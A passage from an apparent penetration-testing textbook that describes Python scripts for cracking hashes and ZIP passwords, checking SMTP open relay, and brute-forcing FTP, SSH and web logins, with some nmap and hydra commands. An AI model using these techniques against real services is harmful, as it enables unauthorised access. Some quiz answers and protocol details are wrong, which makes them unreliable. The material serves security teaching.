In line 38, we got our string, which is the hash digest, as a hex string that needs to be encoded to a byte stream. In line 39, we used Python’s **`if`** condition and compared whether the passwords in the list are equal (**`==`**) to our hash. If they are, then it prints out the results, but if the comparison shows no match (else), it will print out indicating that the hash does not exist on our list. Finally, in line 47 we print out our function:

![](images/Figure-2.15_Part-3.jpg)

**Figure 2.15:** Part 3 - Script Crack MD5 using the word list

We now created two text files: one contains the hash that needs to be cracked, and the other one is our password list:

![](images/Figure-2.15_Part-4.jpg)

**Figure 2.15:** Part 4 - Script Crack MD5 using the word list

As we can see in our script’s output, we got a match and the script gave us the result that our hash is equivalent to the word password.

# [Crack SHA1 with Python](#toc.xhtml_s107a)

Now we are going to create a python script that cracks the SHA1 hashes based on the word list. This time the script logic will be different from our previous MD5 script. The script will take the hash as an input, and try this time to connect to an online word list and find a match of our hash:

![](images/Figure-2.16_Part-1.jpg)

**Figure 2.16:** Part 1 - Script crack SHA1 hashes using the word list

In our script, we import our module (**`urllib`**) which handles all types of communication requests to HTTP and HTTPS so we can read URLs from the internet and import (**`hashlib`**). In lines 5 and 6, we ask the users to enter the hash value and the online word list. In line 7, we use (**`urlopen`**) to read the world-list, and by using utf-8 we convert strings to bytes.

The second part starts from line 9 where we use the (**`for`** loop) and (**`split`**) methods to split strings into a list. In line 10, we use (**`hashlib.` `sha1`**) to pick our encoding algorithm, and then use (**`.hexdigest`**) that takes our string, which is the hash digest and, converts it into a hex string that needs to be encoded to a byte stream.

Starting from line 11, we use the Python’s (**`if`**) condition; if our hash exists in the word list, we print out the results. If it’s not found (**`else`**), it will print out indicating that the hash does not exist in the wordlist:

![](images/Figure-2.16_Part-2.jpg)

**Figure 2.16:** Part 2 - Script crack SHA1 hashes using the word list

When we run our script and put our SHA1 hash and our online word list link, the script will connect to the online world list and return with a result that our hash was found, which is password.

# [Crack Protected Zip Files](#toc.xhtml_s108a)

We often store very important and sensitive files in our storage devices or share those files through the mail. Protecting those files is highly needed to prevent attackers from gaining access to those files, or share with other people securely. There are many ways to protect those files. One of these ways is to zip the files and secure them with a password, but using a weak password allows malicious users who gain access to our system and steal those files, to crack them by using brute-force attacks and the word list. We are going to create a Python script can conduct a brute force attack against protected zip files:

![](images/Figure-2.17_Part-1.jpg)

**Figure 2.17:** Part 1 - Script Crack ZIP protected file

Here, we imported our main modules. The first module is (**`zipfile`**) which reads, creates and extracts the ZIP files. The second main module is (**`threading`**) which allows us to run multiple operations at the same time. Finally, the last optional module (**`colorma`**) is for colored input. In line 8 we printed out the script’s name and its functions.

Starting from line 10, we created our first function (**`zip_crack`**) which has two arguments (**`zipsec`** and **`password`**) to extract our ZIP protected file using passwords from our dictionary list. We used (**`try`**) to test our code, while in line 12 we set a password variable to encode strings to bytes by using (encode). Python 3 uses utf-8 encoding by default. In line 13, we used (**`extractall`**) function to extract our protected ZIP file using the password given from the list - if it exists - and finally printed out the password on the Terminal:

![](images/Figure-2.17_Part-2.jpg)

**Figure 2.17:** Part 2 - Script Crack ZIP protected file

In the second part of our script, we created our second function (**`Main`**). From lines 19 to 20, we asked the user to input the ZIP file name and dictionary name, while from lines 21 to 25 we used the (**`if`**) condition. If the file name input was empty, the script would exist as blank, indicating that there is no input; (else pass) means the script will continue the execution.

Starting from line 27, we set the (**`zipsec`**) variable to handle the extraction of the ZIP file, along with the password, from the first part of our script to specify **`zipfile`** method and point to our input of the ZIP file name. In line 28, we read the dictionary list that we already gave an input (**`pname`**).

In line 30, we used (**`for`** loop) and read lines or dictionary file, while in line 31 we used (**`line.strip`**) to remove newlines. In lines 32 and 33, we used threading to be able to run (**`zip_crack`**) function with the two arguments (**`zipsec`** and **`password`**) simultaneously. Finally, in lines 35 to 36 all the code above in the script is executed:

![](images/Figure-2.17_Part-3.jpg)

**Figure 2.17:** Part 3 - Script Crack ZIP protected file

The result of our code execution is shown previously. Here, we gave the ZIP the protected file name, as well as the dictionary list name and the result was that the password was found in our list, and our script used that password to extract our protected ZIP files.

# [Summary](#toc.xhtml_s109a)

In this chapter, we learned about the different types of encryptions like difference between encoding, encryption, hashing, and obfuscation. We now know the strengths and the weaknesses of each of them. Then we learned about the difference between offline and online credential attacks along with the methods and tools the hackers use to attack each of them. In the second part, we learned how to create a Python script that can generate usernames and passwords that can be used in the brute force attacks. We then learned to create another Python script to attack the MD5 and SHA1 hashes, and finally, we learned how to use Python to crack the ZIP protected files.

In the next chapter, we will learn how to use Python to attack different services such as SSH, FTP, and web authentications.

# [Multiple Choice Questions](#toc.xhtml_s110a)

# [General Questions](#toc.xhtml_s111a)

1.  Symmetric encryption uses two keys to encrypt and decrypt data using public and private keys.

    True/False

2.  AES128 and AES256 are examples of asymmetric encryption.

    True/False

3.  Mask attack is being used to attack hashes that are stored in the SAM file.

    True/False

4.  Hashing always has a fixed length whether the credentials have few or many characters.

    True/False

# [Programming Questions](#toc.xhtml_s112a)

1.  Random modules contain various constants of strings based on ASCII.

    True/False

2.  "file = open("/root/wordlist.txt", "r") python command, is used to write files.

    True/False

3.  (encode utf-8) converts Unicode strings into bytes.

    True/False

4.  "file.readlines()" removes newlines.

    True/False

# [A Programming Challenge](#toc.xhtml_s113a)

You have successfully exploited a website abusing SQL-Injection vulnerability and extracted all hashes from the database. Through hash identifiers, you find out SHA256 hashes, create a Python script that can crack SAH256 hashes using the dictionary.

# [Assessment](#toc.xhtml_s114a)

# [General Questions](#toc.xhtml_s115a)

1.  False
2.  False
3.  False
4.  True

# [Programming Questions](#toc.xhtml_s116a)

1.  False
2.  False
3.  False
4.  False

# [Further Reading](#toc.xhtml_s117a)

*   **Symmetric Encryption**: **[https://www.sciencedirect.com/topics/computerscience/](https://www.sciencedirect.com/topics/computerscience/)**
*   **Asymmetric Encryption**: **[https://www.sciencedirect.com/topics/computerscience/](https://www.sciencedirect.com/topics/computerscience/)**
*   **ASCII Table**: **[http://www.asciitable.com/](http://www.asciitable.com/)**
*   **Obfuscation Techniques**: **[https://core.ac.uk/download/pdf/82023211.pdf](https://core.ac.uk/download/pdf/82023211.pdf)**
*   **Hashlib Module**: **[https://docs.python.org/3/library/hashlib.html](https://docs.python.org/3/library/hashlib.html)**

# [CHAPTER 3](#toc.xhtml_c03)

# [Service and Applications Brute Forcing with Python](#toc.xhtml_c03)

In this chapter, we will learn how to crack FTP and web login pages using famous tools such as hydra and burp-suite, attack online services such as FTP, SMTP, SSH, and broken web authentication using Python, and create our script along with how to add any functions needed in that script. We will use the brute force attack based on a list of words to attack those services which abuse through weak or common passwords.

# [Structure](#toc.xhtml_s118a)

In this chapter, the following topics will be covered:

*   Services Brute Forcing
*   SMTP Brute Forcing
*   FTP Brute Force Attack
*   SSH Brute Force Attack
*   Web Broken Authentication

# [Objectives](#toc.xhtml_s119a)

By the end of this chapter, you will understand the concept of brute forcing, what is SMTP service, understand the SMTP protocol commands and how to communicate with the SMTP server, in the practical part, you will be able to create a Python script to identify SMTP **`openrelay`**. You will understand how to use a hydra tool to brute force FTP server, you will be able to create a Python script to the brute force FTP using the dictionary, and able to brute force SSH using the dictionary. In the last part of the chapter, you will be able to use the **`burp suite`** tool to brute force web applications and create a Python script to brute force the login page of the web application.

# [Services Brute Forcing](#toc.xhtml_s120a)

Attacking online services can occur in many ways; one of these ways is attacking services authentication. Usually, when a company sets up a new service or application, they keep the username as default and they only change the password. However, changing the password does not always follow the security policy; in many cases, they use common or weak passwords which make those services vulnerable to Brute-Force attacks.

# [SMTP Brute Forcing](#toc.xhtml_s121a)

We will start talking about how the **Simple Mail Transfer Protocol** (**SMTP**) server works in the first place so we can learn and understand what types of commands we should send through python.

SMTP commands are used to connect to the SMTP server. We will also learn about more feature commands that are supported by the SMTP server, which are called **Extended SMTP** (**ESMTP**):

*   **`Hello`**: When a client attempts to connect to the SMTP server, it sends a (**`Hello`**) command to identify itself and establishes a connection to the SMTP server. **`EHLO`**. Here is a command that acts like **`HELLO`**, and notifies the SMTP server that the client wants to use the ESMTP protocol.
*   **`MAIL FROM`**: It conveys the sender’s email address to the server. If the server accepts the email address, it will reply with code 250 reply OK.
*   **`RCPT TO`**: It conveys to the server the recipient email address, and you can add many recipients email addresses.
*   **`DATA`**: It is responsible for delivering attachments, message content, message body, and so on.
*   **`RSET`**: This command will abort the message sending process, which means that the connection will not be closed.
*   **`QUIT`**: It will be responsible for closing the connection.
*   **`VRFY`**: This command will be sent from the client to the server to verify if the username exists on the SMTP server or not. The **`VRFY`** command is not recommended to be allowed from the SMTP servers as it allows the attacker to remotely enumerate usernames.
*   **`EXPN`**: This command also acts like VRFY but it is used to verify a list of usernames, not only one username every time.
*   **`NOOP`**: This command is sent by the client to ensure the connection to the server is still open.
*   **`AUTH`**: This command allows the clients to authenticate their credentials in the SMTP server.
*   **`STARTTLS`**: The connection between client and server in SMTP usually uses plain text that can be easily detected. So, the **`STARTTLS`** command allows the client to use **Transport Layer Security** (**TLS**) to ensure secure communication.
*   **`SIZE`**: This command will allow the client to inform the server with the sent size of the message, and the server will use that command as well to inform the client about the maximum sent size of the message.

    One of the attacks that have been discovered in SMTP protocol and, affects SMTP servers is (**`SMTP OPENRELAY`**). OpenRelay is a configuration in SMTP servers that allows anyone to remotely send emails through it, not only the known users. Attackers used that vulnerability to send phishing emails, and so users will receive spoofed mails in the mail inbox.

*   **`TIP`**: You can install any available free SMTP server online on your windows machine. Mercury SMTP server or Surgemail will allow you to understand every function on the SMTP server and configure it easily.

SMTP protocol commands are used to verify the existence of this vulnerability in any SMTP server. There is an NSE script in NMAP that we can use to check if the SMTP server is vulnerable or not. The Nmap NSE script for OpenRelay is: **`nmap -sV --script smtp-open-relay -v <target>`**:

![](images/Figure-3.1_Part-1.jpg)

**Figure 3.1:** Part 1 - NMAP script scan for SMTP OpenRelay

As we can see in *[Figure 3.1](#c03.xhtml_fig3_1)* we have run **`nmap`** command **`nmap -sV --script smtp-open-relay -v <target>`** that identify OpenRelay on the target host.

The NMAP NSE script examines **`OpenRelay`** through several tests (16). If it is vulnerable, it will yield the result **`“Server is an OpenRelay”`**. So, let’s create a sample Python script to check the SMTP server for **`OpenRelay`** and understand how it works in the background:

![](images/Figure-3.1_Part-2.jpg)

**Figure 3.1:** Part 2 - Script used for scanning SMTP OpenRelay

As we can see in *[Figure 3.1](#c03.xhtml_fig3_1a)*, in part 2 we have imported (**`Smtblib`**) module which handles all communication features between SMTP clients and servers: such as sending or receiving emails, authentication, and run SMTP server commands.

We imported (**`email.mime.tex`**t) module which allows us to send more fancy emails that have more features through SMTP, like emails with attachments or HTML code or hyperlinks. The **Multipurpose Internet Mail Extensions** (**MIME**) is the most used email type that allows us to combine HTML and plain text. We have added text as not all emails can display HTML content; so, we used text emails.

From lines 5 to 8, we ask the user to mention the target address and port since SMTP can be run in any other port rather than the default port 25, and we put the sender and the recipient email addresses.

From lines 9 to 11, we use (**`email.utils.formataddr`**) which takes two tuples: the command that will be sent to the SMTP server, and the email address. In line 13, we use (**`smtplib.smtp`**) to connect to the target host with the port we entered. In line 14, we set debug to **`True`** to see the communication between our script and the SMTP server.

From lines 15 to 20, we use (**`try`**) to test our code and send the sender and recipient email using relay function and send them as a string: if they are vulnerable, it will show on the screen.

If the targeted SMTP server is configured to ban relay, the response will be **`“relaying blocked”`** with error code 550 as we see in the following screenshot:

![](images/Figure-3.1_Part-3.jpg)

**Figure 3.1:** Part 3 - Script used for scanning SMTP OpenRelay

If the SMTP server is vulnerable to **`OpenRelay`**, the response code will be 220 when you send the (**`rcpt to`**) as we see in the following screenshot:

![](images/Figure-3.1_Part-4.jpg)

**Figure 3.1:** Part 4 - Script used for scanning SMTP OpenRelay

As we can see, the connection between our script and the SMTP server occurs because we allow debugging in our script. When we connect to the SMTP server, it replies with a function that we can use (like **`AUTH LOGIN – ETRN-`**, and so on) then it sends both the sender and recipient emails and replies with 250 code, which signifies their acceptance by the mail server; and finally, we send (**`DATA`**).

# [FTP Brute Force Attack](#toc.xhtml_s122a)

**File transfer protocol** (**FTP**) is one of the most used services by companies, as it is one of the standard network protocols that is used to transfer files between hosts. Those hosts can be two computers or two servers. FTP is based on client-server; so, the user connects to the server using FTP client. The FTP server can be accessed through the network level using port 21 (the default port of FTP) or through port 80 if the FTP allows using web access. FTP is one of the first services the hacker looks for to gain access to sensitive files.

Before we move to create our Python script that brute force FTP server, we are going to see what existing tools support the brute force FTP servers. For that, we are going to use one of the most famous tools that support brute force attacks, which is called (HYDRA) and is supported by Kali Linux.

The following example is showing a dictionary attack against an FTP server using Hydra tool:

![](images/Figure-3.2.jpg)

**Figure 3.2:** Attack FTP Server using Hydra

As we can see, we used Hydra -l admin, specified the username **`admin –P`**, and mentioned the dictionary list -v for verbose mode and the target FTP server. So, let’s identity an open service on a target host. We are going to use **`nmap scan`**, **`nmap -PN -sS -sV -T4 192.168.25.131`**:

![](images/Figure-3.3.jpg)

**Figure 3.3:** NMPA port Scan using SYN Scan

The results show that the target host is using the Xlight FTP server. So, let’s create a Python script that can launch a Brute-Force attack on the Xlight FTP server based on the words list.

First of all, we need to import the necessary modules. We are going to import the (**`ftplib`**) module that handles all FTP communication. Also, we need to **`import sys`** which is a built-in module that can deal with system files as we need to attach our password list and socket module so we can **`test port status`** and (**`colorama`**) which gives colored results in case the correct password was found:

![](images/Figure-3.4_Part-1.jpg)

**Figure 3.4:** Part 1 - Script attack FTP Server Using Dictionary

After we have imported all our modules, we set the victim variable to (**`sys.argv`**) which is a command-line argument that passed to our Python script. As we can see, we have set two arguments: **`victim`** and (**`listfile`**). Before we brute-force the FTP server, we need to check if the port is open or not. Therefore, we have created a function called (**`def scanner()`**).

In line 11, we define the socket which sends messages across the networks, and (**`AF.INET`**) which represents domains like [www.domain.com](http://www.domain.com) or IPV4 like 127.0.0.1. The second part is the default (**`SOCK_STRAM`**). We will talk about networking using Python in more detail in *[Chapter 4, Services Identifications - Ports and Banner](#c04.xhtml).*

In line 12, we try to connect to port **`21`** which assigns to the FTP service. From line 13 to line 15, we check if the port is open to continue the script. Also, from line 16 to line 18, if the port is closed, we terminate the script running by (**`sys.exit()`**):

![](images/Figure-3.4_Part-2.jpg)

**Figure 3.4:** Part 2 - Script attack FTP Server Using Dictionary

We created another function with two arguments (**`def dictionary (target,listfile)`**), and then line 22 sets the (**`passfile`**) variable to load the password list which will be given by the user, and read the lines of the password file. In line 24, we pass the target and the password to the next function, and then we have to mention (except Exception) which means *handle all kinds of errors*:

![](images/Figure-3.4_Part-3.jpg)

**Figure 3.4:** Part 3 - Script attack FTP Server Using Dictionary

The last function that launches the actual attack is in line 31 where we set **`ftp`** variable to **`ftblib.FTP`** acts as FTP client side, along with mentioning the target that it needs to connect to. Afterwards, the user needs to be specified as an admin, assuming that it's the default username of the targeted FTP server.

In line 33, remove the white-space, including carriage return and newline, from the password file, and pass them to **`ftp.logn()`**. Check the credentials’ validity, print out the correct credentials if they are found, and finally call the two functions: **`scanner()`** to be run first to check port status, and then the dictionary function which reads the password file and passes it to **`attackftp()`** function:

![](images/Figure-3.4_Part-4.jpg)

**Figure 3.4:** Part 4 - Script attack FTP Server Using Dictionary

As we can see, we have mentioned the IP address of the target file in the first argument, and the password list in the second argument. The script starts to check the port status and then tries every password on the list with the user admin until it finds the correct credentials.

# [SSH Brute Force Attack](#toc.xhtml_s123a)

**Secure Shell** (**SSH**) Protocol provides secure communication among different networks internally or remotely. It was designed to be a replacement for Telnet protocol. SSH is one of the protocols that is targeted by attackers; one of these attacks is the brute force attack.

Before we learn how to crack SSH using python, we will learn about different SSH authentication methods. There are many methods of SSH authentication, but we are going to talk about the most popular methods:

1.  **Public key authentication**: This method is based on public-key authentication on both client and server. This method requires the client to have a key pair. This key is generated by asymmetric encryption such as RSA or DSA.

    The first step of the process is: the client sends the public key to the server. If the key is listed on the server-side, the client sends the data to the server using a private key along with the public key.

2.  **Password authentication**: It's the basic method of authentication that requires the user to use credentials for authentication.
3.  **Host-based authentication**: This method of authentication is based on a white-list which allows access only to certain hosts. The server has a list of public keys of allowed hosts. So, if any other host uses its public key, it will not authenticate.
4.  **Keyboard authentication**: It's based on a human operator as a client. When a client connects to a server, a prompt in the form of questions are presented, and so the client answers each prompt. Note that questions are virtually unlimited.

Now we will create a script that cans brute force the SSH server using a password list. The script will be divided into many parts so we can understand each line of our code:

![](images/Figure-3.5_Part-1.jpg)

**Figure 3.5:** Part 1 - Script attack SSH Server Using Dictionary

In the first part of the script, we import (**`pexpect`**) which is a module that controls and automates other programs or services like SSH, FTP, Telnet, and so on. Since we want to deal with SSH only, we import the sub-package (**`pxssh`**) from **`pexpect`** module, along with (**`threading`**); and run many functions at the same time. Finally, we import (**`time`**) if we want to set time in seconds between each connection to the remote SSH.

From lines 6 to 8, we make an input to allow user input to provide the script with the necessary parameters it needs to run; such as the target IP address, the password list and the username (**`root`**) or (**`admin`**) which is usually left by default.

In line 9, we read the password file which we provided. In line 10, we set (**`Found`**) to (**`false`**), which is indicated to a Boolean variable that keeps the following password or characters that we are searching for. We set it to **`False`** by default, but once the password is found we will change it to (**`True`**).

In line 13, we create a function called (**`connect`**) which takes three arguments (**`thost`**, **`username`**, and **`password`**). In line 14, we set (**`Found`**) to the global variable which can be accessed inside or outside the function. In line 15, we use try-except to test our code.

In line 16, we set (s) to (**`pxssh.pxssh`**) when handling SSH connections and it also uses shell prompt with the target host. In line 17, we use **`pxssh`** to log in using a username and password.

In line 18, we will disable public key authentication and force authentication with a password. In line 19, we print out the password if it is found. In line 20, we turn the global variable to true. Finally, in lines 21 and 22, we add exception and print it out if the password is not found:

![](images/Figure-3.5_Part-2.jpg)

**Figure 3.5:** Part 2 - Script attack SSH Server Using Dictionary

As we can see, we entered the target IP address, the password list, and username, and the script was successfully able to find the target SSH password.

We will use another famous python module (**`paramiko`**) that is used to connect to SSH and execute commands after being connected. The script in *[Figure 3.5](#c03.xhtml_fig3_5)* part 1 from line 13 to line 22 will scan a range of IP addresses for an open SSH service which is using port **`22`** by default. Then we provide the credentials we have found in our previous script that brute force SSH.

The script we are going to create will automate both the process of checking every IP address inside the network for open SSH service, and the process of uploading a remote shell in every Open SSH service. We are going to separate the code into many parts so we can understand every line in our script:

![](images/Figure-3.6_Part-1.jpg)

**Figure 3.6:** Part 1 - Automated Script attack SSH Server Using Dictionary – Imported functions

In *[Figure 3.6](#c03.xhtml_fig3_6)* part 1, In the first line, we have written **`(#!/usr/bin/python3`**) which informs the operating system of the interpreter’s location in case you installed many versions of python. From lines 3 to 8 we imported the modules we are going to use. The first module is (**`os`**) that handles many functions of reading, writing, and saving files on disk. The second module is (**`re`**) which provides the regular expressions **`regex`** or **`regexp`** which use special characters that help in specific pattern search. Regular expressions use the backslash character (**`\`**) which allows us to use special characters without invoking their special meaning as we cannot mix between Unicode strings (**`str`**) and 8-bit strings (bytes).

We imported the (**`time`**) module so we can set the time between each connection to the remote host, (**`sys`**) which deals with Python run-time environment, and socket which deals with network connection under TCP, ICMP. We will talk more about this module in the next *[Chapter 4, Python Services Identifications - Ports and Banner](#c04.xhtml)*:

![](images/Figure-3.6_Part-2.jpg)

**Figure 3.6:** Part 2 - Automated Script attack SSH Server Using Dictionary

In lines 11 and 12, we have provided the credentials that we have found when we ran our previous script that brute force SSH service in *[Figure 3.5](#c03.xhtml_fig3_5)*, and line 14 print a comment that describes the purpose of the next part of our code. In line 15, we set the lifeline variable to **`re.compile`** which compiles the regular expression pattern into a regular expression object that is used for matching; the (**`r`**) in this case is a string prefix that is related to strings, not to **`regex`**. We use (**`r`**) to prevent python from using backslash character as an escape character. In line 16, we set report as a variable to the response we want to receive when we start scanning for live SSH:

![](images/Figure-3.6_Part-3.jpg)

**Figure 3.6:** Part 3 - Automated Script attack SSH Server Using Dictionary

In line 18, we use **`for`** loop so we can specify the IP address range we want to scan, and in this case, we will mention only the last octet of the IP address. In line 19, we mention the IP address range without the last octet, as it will be provided from line 18, and we put it inside **`str()`** as a string.

In line 20, we use the **`ping`** method to detect any live IP address, and (**`-c2`**) sends two packets only to prevent jamming the network. In line 21, (**`stdout.flush`**), which is the Python standard out, is buffered (which means it will write everything in the buffer to the Terminal because normally **`STDOUT`** is redirected to something other than a Terminal.

Line 22 reads the lines that were generated from the **`ping`** method we applied in line 20. From lines 25 to 27, we use (**`re.findall()`**) regex which will return a list of all the matches in a single step, and then print the response (**`line`**) from line 16:

![](images/Figure-3.6_Part-4.jpg)

**Figure 3.6:** Part 4 - Automated Script attack SSH Server Using Dictionary

In line 28, we set sock variable to **`socket.socket()`** which handles network connection from a low level. In line 29, we set a timeout between connections (0.5) in seconds. In lines 31 and 32, we try our code and connect to IP address that is found alive through port **`22`**. In line 34, we used **`paramiko.SSHClient()`** to make a connection through SSH and transfer files or execute commands. When we try to connect to any remote SSH, a message stating that the remote server is not informed by this machine will pop up. So, **`set_missing_host_key_policy()`** is made for that purpose:

![](images/Figure-3.6_Part-5.jpg)

**Figure 3.6:** Part 5 - Automated Script attack SSH Server Using Dictionary

In line 36, we connect to the remote SSH server with the provided credentials. In line 38, the first part of the line is (**`stdin, ssh_stdout, ssh_stderr`**) which is part of SSHClient with command passed.

When we execute that part, the response returns as a tuple (**`stdin,stdout,stderr`**):

*   **`stdin`** is for writing a file, as it can be used for commands input.
*   **`stdout`** is what gives the command output.
*   **`stderr`** shows errors that may occur when we execute our command. if there is no error, nothing will show on the screen.

The second part of the line is (**`client1.exec_command('ls /tmp'`**) which executes our command (**`ls`**) that displayed files in (**`tmp`**) directory once we log in.

In lines 29 to 41, results are generated using **`ssh_stdout`** along with any error that occurs when we execute our commands. In lines 42 to 44, we use the SFTP session across an open SSH Transport which handles and performs remote file operations, and we choose to transfer **`passwords.txt`** to the TMP directory on the remote server. From line 46 till 49, we close the SFTP session and use it except for any socket error that shows if we find no live IP address:

![](images/Figure-3.6_Full-code.jpg)

**Figure 3.6:** Full Code - Automated Script attack SSH Server Using Dictionary

When we execute our script, the response is as follows:

![](images/Figure-3.6-Code-execution.jpg)

**Figure 3.6:** Code execution -Automated Script attack SSH Server Using Dictionary

As we saw in the script, we have executed our script and the script start to identify the open SSH on the range of IPs, once it found SSH service it starts brute force SSH password using the dictionary.

# [Web Broken Authentication](#toc.xhtml_s124a)

Almost every company in the world develops a new application to show its services and products, and of course, the number of e-Commerce websites is growing day by day. Every web application has a login page that enables the developers and the authorized personnel to edit and enhance the website in many aspects like coding, content, and design.

Web application becomes a high target for criminals who want to deliver a message to the (Government or Public) sectors or attack those web applications just to show their skills. So, they check the web applications login page and search if those web applications are using weak passwords.

Part of your job as a penetration tester is to check the password complexity while performing a security assessment of internal or external web applications. Before we create a Python script, we will learn how to use Burp-Suite to crack web login pages to understand the concept of how cracking web pages’ login works.

**TIP: Tools required in that part: at your windows virtual machine install (XAMPP) [https://www.apachefriends.org/download.html](https://www.apachefriends.org/download.html), and Damn Vulnerable Web Application (DVWA) [http://www.dvwa.co.uk/](http://www.dvwa.co.uk/) and Burp Suite, [https://portswigger.net/burp](https://portswigger.net/burp).**

1.  After you install XAMPP and download DVWA, move DVWA to (**`C:\xampp\htdocs`**).
2.  The next step is to go to **`config.inc.php.dist`** at (**`C:\xampp\htdocs\DVWA\config`**) and change the name to **`config.inc.php`**.
3.  The next step is to open the **`config`** file and go to line 20 and change the **`db`** password to blank as it is the default password of **`phpmyadmin`**:

    ![](images/Figure-3.7.jpg)

    **Figure 3.7:** DVWA Config page showing the default password is Blank

4.  The last step is to open your browser and go to **`127.0.0.1/dvwa/setup.php`** and click on **`Create database`** and then go to **`http://127.0.0.1/dvwa/login.php`**, enter your credentials, username = admin - password = password.
5.  We need to configure our browser to use a proxy. So, open Firefox and go to **`Options`**, **`Network Settings`**, click on **`Manual proxy configuration`**, and enter your local IP address (**`127.0.0.1`**) and port (**`8080`**), and select **`Use this proxy server for all protocol`** as in the following screenshot:

    ![](images/Figure-3.8.jpg)

    **Figure 3.8:** Proxy Configuration

6.  Open you’re Burp Suite, go to **`Proxy`** > **`Options`**, and make sure that the same local IP and port **`8080`** are marked as in the following screenshot:

    ![](images/Figure-3.9.jpg)

    **Figure 3.9:** Burp Suite Configuration

7.  Open your DVWA in your browser, log in with your credentials, go to DVWA security, and change DVWA security too **`Low`** to avoid getting blocked when we try to brute force:

    One of the security gaps that empowers brute force attack in web applications is that there is no limit on the number of login attempts:

    ![](images/Figure-3.10.jpg)

    **Figure 3.10:** DVWA Security Low

8.  If you open the Brute tab on DVWA and try to put any username and password in, the Burb Suite will intercept the request. As we see in the following screenshot, the credentials are submitted using a GET request. Right-click and send the request to the intruder:

    ![](images/Figure-3.11.jpg)

    **Figure 3.11:** Burp Suite Send Request to Intruder

9.  When you go to the **`Intruder`** tab, you will see many positions assigned in the payload request. Click on clear (**`Clean $`**), and since we only need to assign the position on the password parameter, highlight the password input and click on (**`Add $`**) as in the following screenshot:

    ![](images/Figure-3.12.jpg)

    **Figure 3.12:** Burp Suite Modify Request Parameters

10.  On the **`Positions`** tab, we need to set the payload to (**`1`**) as we are going to brute force one parameter. If we are to brute both username and password, the payload set will be **`2`**. The payload type will be a simple list as we will use the password list method. On **`Payload Options`** load your password list as in the following screenshot:

    ![](images/Figure-3.13.jpg)

    **Figure 3.13:** Burp Suite Load dictionary in our payload

11.  As shown in the preceding screenshot, we have loaded our sample password list, and now we can click on **`Start Attack`**. As we can see in the following screenshot, all requests we sent respond with the same length except for one response that has a different length, which indicates that the right password has been found:

    ![](images/Figure-3.14.jpg)

    **Figure 3.14:** Burp Suite Intruder attack web authentication

In other applications, the right password can be identified through the response code. For example, when you brute force a login page, all wrong passwords will respond with 302 or 404 and the right password will respond with 200\. However, in our example, all responses are in 200, and that’s why we identified through response length. We can use the same method in POST requests.

Now we will create a python script that can brute force web applications login pages. We will separate the script into many parts so we can understand the steps of how the code and its functions will be written:

![](images/Figure-3.15_Part-1.jpg)

**Figure 3.15:** Part 1 - Code attacking Web authentication using dictionary

We start to import our needed modules from line 3 to line 7\. We imported (**`requests`**) which is a standard library that can be used for HTTP requests through Python. We will know more about the requests module in *[Chapter 8, Analyze Web Applications with Python](#c08.xhtml)*.

We imported the second module (**`BeautifulSoup`**) which is the Python standard library for pulling data from **eXtensible Markup Language** (**XML**), **Hypertext Markup Language** (**HTML**) files, and (**`re`**) which provides the regular expressions **`regex`** or **`regexp`** that use special characters for specific pattern search. Finally, we imported (**`colorama`**) to print out colored results.

From lines 9 to 11, we use **`input ()`** for entering the targeted URL as well as password lists, and we put the username as admin since it's the default username for many applications.

From lines 12 to 14, we read the password list and read the lines inside the list, and then we command Python to close reading in line 14 (that line is optional as python automatically closes the file after reading). In line 15, we set **`done`** as a global variable that is equal to **`False`** as we are going to use it later; if we find any result it will be set to True. In line 16, we print out Cracking along with the URL in our Terminal to know what domain we are targeting:

![](images/Figure-3.15_Part-2.jpg)

**Figure 3.15:** Part 2 - Code attacking Web authentication using dictionary

The second part of our script starts from line 18 as we start with trying our code with (**`try`**-**`except`**). In line 19, we set **`r`** to **`requests.get`** which signifies sending a GET request to open the targeted URL, and then we set the response timeout to 10 in seconds. In lines 20 and 21, we except if the server refuses our connection, which in that case will print out **`Server Unavailable`**.

In line 23, we use regular expressions using the **`re.match`** function to find out the **`PHPSESSID`**, and (**`r.headers`**) to send cookies from our request. In line 24, we set (**`session_id`**) group 1 which represents the first matching subgroups in a tuple which is the **`PHPSESSID`**. Finally, we print out the session-ID. In line 26, we set the cookie variable to Session-ID.

In line 27, we set the **`Soup`** variable to **`BeautifulSoup`** class which will be created from an HTML document and parser the settings as HTML. The **`r.text`** is the first value to give it the HTML string from the website. In line 28, we use **`soup.find`** to search for data value user token and print it out in line 29:

![](images/Figure-3.15_Part-3.jpg)

**Figure 3.15:** Part 3 - Code attacking Web authentication using dictionary

In line 31, we use the **`for`** loop so we can try every password in the list. In line 32, we use the **`if`** condition in **`Done`**: the global variable equivalent to **`False`** in line 15\. In line 33, we remove any trailing characters which are the spaces. From line 34 to line 37, we create our payload which contains the username, password, login and user token.

In the first part of line 39, we reply to a post request which contains the URL and the payload. The second part of the line contains the cookies, and the redirection is set to **`False`** to prevent it.

From lines 41 to 42, we reply to the headers. In line 44, in case **`index.php`** was in the results displayed on the page that will be shown after successfully logging in, the results (which are the username and the passwords that are used to log in) should be printed. In that case, the global variable (**`done`**) will be set to **`True`**.

When we run our script, the result should be as in the following screenshot:

![](images/Figure-3.15_Part-4.jpg)

**Figure 3.15:** Part 4 - Executing code attacking Web authentication using dictionary

As we can see above, when we entered our target URL and password file located in the same folder, it printed out the session-ID, user token and finally it gave us the right credentials.

# [Summary](#toc.xhtml_s125a)

In this chapter, we started our journey by learning about SMTP and the different commands that are sent between the client and the server. We were also introduced to different SMTP Python modules and the way to use them to investigate the STMP OpenRelay. Then, we learned how to use Hydra to crack an FTP server, and how to create a Python script to brute force FTP server using the word lists. Then, we moved on to SSH and how to use pexpect Python module to brute force remote SSH. Moreover, we learned how to use paramiko Python module to connect to remote SSH and upload our files. Finally, we learned how to use burp suite to attack web applications’ login pages using brute force, and how to use the method using Python.

In the next chapter, we are going to thoroughly explore Ethernet and WiFi networks and how they work in the background. We are also going to learn about IP, TCP, and UDP headers and how the handshake connections work for both TCP and wireless. In the practical part, we will get familiar with Python socket library and how to use it to perform TCP & UDP scan, identify live hosts; and how to use socket against DNS.

# [Multiple Choice Questions](#toc.xhtml_s126a)

# [General Questions](#toc.xhtml_s127a)

1.  SMTP (RSET) command is responsible for closing the connection between client and server.

    True/False

2.  OpenRelay SMTP vulnerability occurs due to missing SMTP patching.

    True/False

3.  (email.mine.text) handles all communication features between SMTP clients and servers.

    True/False

4.  550 SMTP response code means the request is accepted successfully.

    True/False

# [Programming Questions](#toc.xhtml_s128a)

1.  (pexpect) Python module automates other services such as (SSH, FTP, Telnet).

    True/False

